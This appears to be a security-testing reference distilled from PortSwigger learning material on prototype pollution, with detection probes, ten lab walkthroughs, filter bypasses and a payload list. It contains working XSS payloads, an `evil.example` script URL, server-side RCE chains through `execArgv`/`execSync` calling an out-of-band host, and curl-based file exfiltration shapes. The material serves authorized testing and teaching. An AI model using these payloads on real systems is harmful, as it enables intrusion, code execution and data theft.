# Prototype Pollution

Reference only. This file distills PortSwigger Web Security Academy learning
material (including PortSwigger Research on server-side detection) into
reusable test cases and bypasses. It never grants authorization for any
target. Server-side pollution persists for the lifetime of the Node process
and can break the application — test only systems you own or are explicitly
authorized to test, use non-destructive probes first, and never pollute
production prototypes with functional properties.

## Sources — official topic page URL(s) + date read (2026-11-14)

- https://portswigger.net/web-security/prototype-pollution — "What is
  prototype pollution?" (sources, sinks, gadgets; URL and JSON vectors;
  `transport_url` gadget example). Fetched in full 2026-11-14.
- https://portswigger.net/web-security/prototype-pollution/client-side —
  "Client-side prototype pollution vulnerabilities" (manual + DOM Invader
  source/gadget finding; constructor vector; flawed-sanitization bypass;
  third-party libraries). Fetched in full 2026-11-14.
- https://portswigger.net/web-security/prototype-pollution/server-side —
  "Server-side prototype pollution" (reflection detection; status-code,
  JSON-spaces, and charset overrides; Burp scanner extension; filter
  bypasses; RCE via `fork`/`execSync`, `NODE_OPTIONS`, `shell`/`input`).
  Fetched in full 2026-11-14.
- https://portswigger.net/web-security/prototype-pollution/server-side/lab-remote-code-execution-via-server-side-prototype-pollution
  — official RCE lab solution (`json spaces` confirmation, `execArgv` +
  `--eval` + `execSync` chain). Fetched in full 2026-11-14.
- Official lab solution snippet surfaced via web search 2026-11-14 for
  "Client-side prototype pollution via flawed sanitization" (sanitization
  bypass payloads, `transport_url` gadget, `data:` XSS).
- Lab inventory (10 labs) per the distillation brief, corroborated by
  secondary lab listings (all Practitioner except the Expert exfiltration
  lab; see Coverage).

## When and where to test — features/flows/contexts, when each test applies

Prototype pollution needs three components: a source (input that reaches a
recursive merge), a sink (a function/DOM element enabling code execution),
and a gadget (a property passed to a sink that the object does not define
itself, so the polluted inherited value wins). If any component is missing,
pollution alone is usually unexploitable — but still record the source.

Client-side — test wherever the browser merges user-controllable data:

- URL query string and fragment (`location.search`, `location.hash`) parsed
  by the app or a library into objects.
- JSON input: `postMessage` data, `localStorage`/`sessionStorage` values,
  `history.state`, fetched JSON merged into config/state objects.
- Pages loading third-party libraries that merge options/config (analytics,
  search loggers, UI frameworks, date/chart libraries). Gadgets often live
  in libraries, not app code.
- Any page where DOM Invader (Burp's built-in browser) flags a pollution
  source or gadget — use it to scan as you browse, then verify manually.

Server-side — test Node.js applications (especially Express) wherever JSON
is merged:

- Profile/account update endpoints (`POST/PUT` JSON that returns the updated
  object — prime reflection candidates).
- Any endpoint accepting nested JSON objects that are merged, cloned, or
  defaulted into existing objects (`_.merge`, `_.defaultsDeep`, `extend`,
  custom recursive merges, `Object.assign` with nested objects).
- Admin/maintenance features that spawn child processes (`child_process`
  sinks are often triggered by a different, asynchronous request from the
  pollution request).
- Detection without reflection: any JSON API where you can trigger error
  responses (status override), view JSON responses (indentation override),
  or control reflected content encoding (charset override).

Apply filter-bypass tests whenever `__proto__` is blocked but merging still
occurs. Apply RCE gadget tests only after non-destructive confirmation, and
only on test systems.

## Detection probes — ordered minimal-to-deep probes with expected signals

### Client-side

1. Query-string canary. Load `/?__proto__[foo]=bar` (bracket notation),
   then in the console evaluate `Object.prototype.foo`. Signal: `"bar"` =
   polluted; `undefined` = not via this vector.
2. Dot notation. Try `/?__proto__.foo=bar` and re-check. Signal: some
   parsers accept only one notation.
3. Fragment + JSON sources. Repeat via the fragment
   (`#__proto__[foo]=bar`), via `postMessage` JSON, and via any JSON input
   the page consumes. Signal: pollution through any one source is enough.
4. Constructor vector. Try `/?constructor[prototype][foo]=bar` and
   `/?constructor.prototype.foo=bar`. Signal: pollution despite a
   `__proto__` blocklist.
5. Sanitization bypass. If keys are stripped once, try nested forms such as
   `__pro__proto__to__[foo]=bar` and `constconstructorructor[protoprototypetype]
   [foo]=bar` so the dangerous key survives one strip pass. Signal: `foo`
   appears on `Object.prototype` after the bypass form but not the plain
   form.
6. DOM Invader scan. Enable DOM Invader's prototype-pollution option in
   Burp's browser and browse normally. Signal: reported sources and
   gadgets, sometimes with an auto-generated PoC. Always verify manually.
7. Gadget hunt (manual). Read the app's JS and libraries for properties
   read from objects that do not define them (config options, callbacks,
   URLs, template names). Use the getter-trap technique: define a getter on
   `Object.prototype` for a candidate property that logs a stack trace when
   accessed, reload with execution paused at a `debugger` statement, and
   see whether/where the property is read and passed to a sink
   (`innerHTML`, `eval`, `setTimeout` with a string, script `src`).

### Server-side (non-destructive first)

1. Reflection probe. Send a JSON update with
   `"__proto__": {"foo": "bar"}` and inspect the response object. Signal:
   `foo` appears in the returned object (via `for...in` enumeration of
   inherited properties) = polluted.
2. JSON-spaces override. Pollute with `"__proto__": {"json spaces": 10}`,
   then re-request any JSON endpoint and view the Raw response. Signal:
   indentation increases. Reset by polluting with the default value. This
   is the safest confirmation probe and is reversible.
3. Status-code override. Find an error response, note its status, pollute
   with `"__proto__": {"status": 418}` (any obscure 400–599 code), and
   re-trigger the error. Signal: error status changes to the polluted
   value. (Codes outside 400–599 default to 500 in Node, so they prove
   nothing — stay in range.)
4. Charset override. Pollute with `"__proto__": {"content-type":
   "application/json; charset=utf-7"}` and send a UTF-7-encoded reflected
   value (e.g. `+AGYAbwBv-` for `foo`). Signal: the value decodes in the
   response = polluted.
5. Filter-bypass probes. If `__proto__` is filtered, retry detection probes
   with `constructor.prototype` paths and obfuscated keys (see bypass
   library). Signal: detection signals return.
6. Scanner extension. For breadth, run the Server-Side Prototype Pollution
   Scanner Burp extension over in-scope proxy history (full scan sends many
   requests — only on authorized test systems).
7. Gadget/RCE probing (test systems only). After confirmation, probe for
   child-process creation with a Collaborator interaction payload
   (`shell`/`NODE_OPTIONS` — see lab 9). Only proceed to command execution
   on systems you own; a Collaborator DNS hit is sufficient proof of the
   sink without running destructive commands.

## Test cases — one numbered entry per lab

### 1. Client-side prototype pollution via browser APIs — Practitioner

- Technique taught: gadgets in browser-provided JavaScript APIs can turn
  pollution into DOM XSS even where the application's own code looks safe;
  PortSwigger Research found widespread gadgets in common browser APIs.
- Steps: (1) Find a pollution source with the query/fragment canary probes
  and confirm via `Object.prototype` inspection. (2) Use DOM Invader to
  scan for gadgets, including ones in browser APIs and imported libraries.
  (3) Pollute the gadget property with a value that reaches a sink (e.g. a
  `data:` URL or attacker-controlled script URL) and confirm execution in
  your own browser.
- Key pattern: source (URL/JSON) → gadget property (often in a library or
  browser API surface) → sink. DOM Invader is the recommended discovery
  tool; manual JS review confirms the chain.

### 2. DOM XSS via client-side prototype pollution — Practitioner

- Technique taught: the canonical chain — pollute `transport_url`, inherit
  it into a config object, reach a script `src` sink.
- Steps: (1) Confirm the source: `/?__proto__[foo]=bar`, check
  `Object.prototype.foo`. (2) Read the app JS; find the logger/config code
  that appends a `<script>` using `config.transport_url` when present, with
  no `transport_url` set by the developers. (3) Pollute it:
  `/?__proto__[transport_url]=data:,alert(1);//` (trailing `//` comments
  out the hard-coded `/example.js` suffix). (4) Confirm the alert fires in
  your own browser.
- Key payloads: `/?__proto__[transport_url]=//evil.example` (external
  script) and the `data:,alert(1);//` form (self-contained).

### 3. DOM XSS via an alternative prototype pollution vector — Practitioner

- Technique taught: when `__proto__` is stripped, reach the prototype via
  `constructor.prototype`.
- Steps: (1) Confirm plain `__proto__` vectors fail (defence strips the
  key). (2) Try `/?constructor.prototype.foo=bar` and
  `/?constructor[prototype][foo]=bar`; confirm via `Object.prototype.foo`.
  (3) Apply the same gadget chain as lab 2 with the constructor path, e.g.
  `/?constructor[prototype][transport_url]=data:,alert(1);//`.
- Key insight: every object has a `constructor` pointing at its constructor
  function, whose `prototype` is `Object.prototype` — equivalent access
  without the `__proto__` string. This also bypasses Node's
  `--disable-proto` flags.

### 4. Client-side prototype pollution via flawed sanitization — Practitioner

- Technique taught: single-pass, non-recursive key sanitization can be
  bypassed by nesting the blocked string inside itself.
- Steps: (1) Try `__proto__.foo`, `__proto__[foo]`,
  `constructor.prototype.foo` — all stripped, no pollution. (2) Read the
  JS: a `sanitizeKey()` blocklist strips dangerous keys but does not apply
  recursively. (3) Inject nested forms so one strip pass leaves the
  dangerous key: `__pro__proto__to__[foo]=bar`,
  `__pro__proto__to__.foo=bar`,
  `constconstructorructor[protoprototypetype][foo]=bar`. (4) Confirm
  pollution, then target the `transport_url` gadget:
  `/?__pro__proto__to__[transport_url]=data:,alert(1);`.
- Key payloads: the nested-key forms above. General rule: if a filter
  removes `X` once, embed `X` inside itself (`X` with `X` inserted in the
  middle) so removal reconstructs `X`.

### 5. Client-side prototype pollution in third-party libraries — Practitioner

- Technique taught: gadgets live in imported libraries; DOM Invader finds
  them faster than manual review of minified code.
- Steps: (1) Enable DOM Invader with prototype-pollution scanning and
  browse the app. (2) Note sources found in the URL fragment
  (`location.hash`) parsed by a third-party library, and gadgets the
  library exposes (in the lab, a `hitCallback` property passed to
  `setTimeout()`). (3) Use the DOM Invader-generated PoC or craft the
  fragment payload manually, e.g.
  `#__proto__[hitCallback]=alert(document.cookie)` delivered via a page
  that navigates the victim's browser to the target URL with that fragment.
  (4) Confirm execution in your own browser.
- Key pattern: fragment-based source + library gadget + string sink
  (`setTimeout`/`setInterval` with a string argument, `eval`, `innerHTML`).

### 6. Privilege escalation via server-side prototype pollution — Practitioner

- Technique taught: merging user-controlled JSON into the user object lets
  an attacker add properties (e.g. an admin/role flag) that authorization
  checks later read.
- Steps: (1) Find a user-data update endpoint that merges JSON and returns
  the updated user. (2) Confirm pollution via reflection (probe 1). (3)
  Add the privilege property the application checks (e.g. `"isAdmin": true`
  or a role field — determine the exact property from responses/behaviour,
  not by guessing blindly). (4) Confirm escalation by accessing a
  privileged function with your own test account. Prefer the
  non-destructive detection probes first; only set functional properties on
  test systems.
- Key request shape: JSON update body containing both normal fields and
  the privilege property at the merged level (via `__proto__` or direct
  merge, depending on the sink).

### 7. Detecting server-side prototype pollution without polluted property reflection — Practitioner

- Technique taught: status-code, JSON-spaces, and charset overrides detect
  pollution when nothing is reflected.
- Steps: (1) Pick a JSON endpoint and a way to trigger an error response.
  (2) Apply the three overrides in turn (detection probes 2–4 above):
  `json spaces` indentation change (check Raw view), `status` override
  with an obscure 400–599 code, UTF-7 `content-type` override with an
  encoded reflected value. (3) Any consistent behaviour change confirms
  the source. (4) Reset `json spaces` to the default to leave the process
  clean.
- Key payloads: `{"__proto__": {"json spaces": 10}}`,
  `{"__proto__": {"status": 418}}`,
  `{"__proto__": {"content-type": "application/json; charset=utf-7"}}`.

### 8. Bypassing flawed input filters for server-side prototype pollution — Practitioner

- Technique taught: `__proto__` filtering is bypassable via obfuscation and
  via the constructor path; `--disable-proto` flags fall to the constructor
  technique too.
- Steps: (1) Confirm plain `__proto__` payloads are filtered (detection
  probes fail). (2) Retry with `constructor.prototype` JSON paths:
  `{"constructor": {"prototype": {"json spaces": 10}}}`. (3) Retry with
  obfuscated keys (nested-strip forms, case/encoding variants the parser
  normalizes). (4) Confirm with a non-destructive override probe.
- Key payload shapes: constructor-nested JSON; nested-strip key forms from
  lab 4 adapted to JSON keys.

### 9. Remote code execution via server-side prototype pollution — Practitioner

- Technique taught: polluted `execArgv` reaches `child_process.fork()` and
  `--eval` runs arbitrary JavaScript, chained into `execSync()` for system
  commands.
- Steps (test systems only): (1) Confirm pollution on the address-update
  JSON endpoint via the `json spaces` probe. (2) Find the asynchronous
  trigger: an admin maintenance-jobs feature that spawns child processes.
  (3) Pollute `execArgv` with `--eval=require('child_process').execSync(
  'curl https://<collaborator>.oastify.com')` and trigger the jobs;
  Collaborator DNS interactions confirm the sink. (4) Only on a system you
  own, replace the command with the intended proof action and re-trigger.
- Key payload:
  `{"__proto__": {"execArgv": ["--eval=require('child_process').execSync(
  '<command>')"]}}`. Alternative vectors from the theory page:
  `shell` + `NODE_OPTIONS` (`--inspect=<collaborator>`) to detect child
  process creation, and `shell` + `input` against `execSync()` (e.g.
  `shell: "vim"`, `input: ":! <command>\n"`).

### 10. Exfiltrating data via server-side prototype pollution — Expert

- Technique taught: the same child-process gadgets used for RCE can carry
  file contents out (e.g. via `curl` reading `stdin`, or `xargs`), turning
  pollution into data exfiltration.
- Steps (test systems only): (1) Confirm pollution non-destructively. (2)
  Identify the child-process sink and a Collaborator interaction proof as
  in lab 9. (3) Shape the command so the target file's contents are sent to
  the Collaborator endpoint (e.g. `curl -d @-` to POST `stdin` contents, or
  `xargs` to convert `stdin` into command arguments). (4) Confirm receipt
  of the exfiltrated test data at the Collaborator/out-of-band channel.
  Never exfiltrate real data: use a planted canary file containing a known
  marker on a test system.
- Key patterns: `shell`/`input` + `curl -d @-`; `execArgv` + `--eval` +
  `execSync('curl ... --data-binary @<file>')` shapes. The exact gadget
  depends on the sink; the detection and confirmation discipline is the
  same as lab 9.

## Bypass library — grouped by defense

### Pollution vectors + filter bypasses

- Bracket vs dot notation: `__proto__[x]` vs `__proto__.x` — parsers differ;
  try both, in query string, fragment, JSON bodies, and web messages.
- Constructor path: `constructor.prototype.x`, `constructor[prototype][x]`
  — reaches `Object.prototype` without the `__proto__` string; defeats
  `__proto__` blocklists and Node `--disable-proto=delete/throw`.
- Nested-strip bypass: embed the blocked string inside itself
  (`__pro__proto__to__`, `constconstructorructor`,
  `protoprototypetype`) so a single non-recursive strip reconstructs it.
- JSON key handling: `JSON.parse` preserves `__proto__` as an own key
  (unlike object literals), so JSON input is a reliable vector into merges.
- Merge sinks to look for: recursive `merge`/`extend`/`defaultsDeep`/`clone`
  helpers, `Object.assign` on nested objects, query-string parsers that
  build nested objects (`qs`-style), and any "deep set" helper.

### Gadget and sink notes

- A property is only a gadget if the consuming object does not define it
  itself (own properties win over inherited ones) and the object is not
  created with a `null` prototype.
- Client sinks: script `src` (config URL), `innerHTML`, `eval`,
  `setTimeout`/`setInterval` with strings, template/URL properties in
  libraries. Gadget properties are often config options with defaults.
- Server sinks: `child_process.spawn/fork/exec/execSync` options
  (`execArgv`, `shell`, `input`, `env`/`NODE_OPTIONS`), Express `json
  spaces`, `http-errors` status, `body-parser` charset, template-engine
  options. Detection gadgets (status/spaces/charset) are safe; execution
  gadgets are test-systems-only.

## Payloads — grouped functional payload strings/request shapes

Client-side URL vectors:

```
?__proto__[foo]=bar
?__proto__.foo=bar
?constructor.prototype.foo=bar
?constructor[prototype][foo]=bar
#__proto__[foo]=bar
?__pro__proto__to__[foo]=bar
?constconstructorructor[protoprototypetype][foo]=bar
?__proto__[transport_url]=data:,alert(1);//
?__proto__[transport_url]=//evil.example
```

Server-side JSON vectors:

```json
{"__proto__": {"foo": "bar"}}
{"__proto__": {"json spaces": 10}}
{"__proto__": {"status": 418}}
{"__proto__": {"content-type": "application/json; charset=utf-7"}}
{"constructor": {"prototype": {"json spaces": 10}}}
{"__proto__": {"execArgv": ["--eval=require('child_process').execSync('<cmd>')"]}}
{"__proto__": {"shell": "node", "NODE_OPTIONS": "--inspect=<collab>.oastify.com"}}
{"__proto__": {"shell": "vim", "input": ":! <cmd>\n"}}
```

Gadget-confirmation (browser console):

```js
Object.prototype.foo  // "bar" = polluted
Object.defineProperty(Object.prototype, 'PROP', { get() { console.trace(); return 'polluted'; } })
```

## Impact notes — what a confirmed finding proves

Client-side pollution chained to a gadget proves DOM XSS against any user
who visits a crafted URL (query/fragment) — with the usual XSS impact
(session theft, actions as the victim). Server-side pollution proves
process-wide control of inherited properties: privilege escalation when
authorization reads a polluted property, and RCE when a child-process
gadget is reachable. Pollution without a gadget is still a real weakness
(it shows unsanitized merging into prototypes) but should be reported with
its impact stated honestly: unexploitable alone, dangerous in combination.
Always confirm with the non-destructive probes before claiming exploitability.

## Safe-testing notes — own test accounts/flows only, no real-money manipulation, no destructive agent actions on live systems, race tests bounded (no DoS-scale concurrency), no real PII exfiltration

- Server-side pollution is persistent and can DoS the process: use only
  the non-destructive detection probes (reflection, `json spaces`, status,
  charset) on any shared/test system, and reset `json spaces` afterwards.
  Never set functional properties (`isAdmin`, `env`, `shell`, `execArgv`)
  on production or shared systems.
- RCE/exfiltration payloads only on systems you own or in authorized labs.
  Prove child-process sinks with a Collaborator interaction, not with
  destructive commands. Never exfiltrate real files or real data — use
  canary markers on test systems.
- Client-side testing: only in your own browser against test accounts;
  never deliver a polluting URL to a real user.
- Do not retain or act on any real data encountered via pollution; report
  the mechanism and the class of impact.

## Coverage — labs enumerated (count), pages fetched, gaps

- Labs enumerated: 10 (9 Practitioner, 1 Expert), matching the brief and
  corroborated by secondary listings. No additions/removals found.
- Pages fetched (official, 2026-11-14): prototype-pollution main page,
  client-side page, server-side page (both halves), RCE lab solution page.
  Official solution text for the flawed-sanitization lab was additionally
  available via search snippet.
- Gaps (recorded, not invented): individual lab pages for labs 1–8 and 10
  were not fetched, and the "browser APIs" sub-page was not fetched; their
  steps are distilled from the official theory pages (which describe each
  vector/gadget class in full) plus corroborating lab descriptions. The
  exfiltration lab's exact sink is not detailed on the fetched theory
  pages; its entry describes the general RCE-to-exfiltration pattern from
  the fetched `shell`/`input`/`curl` material and is marked accordingly.
  No lab was attempted or solved; no PortSwigger account was created.
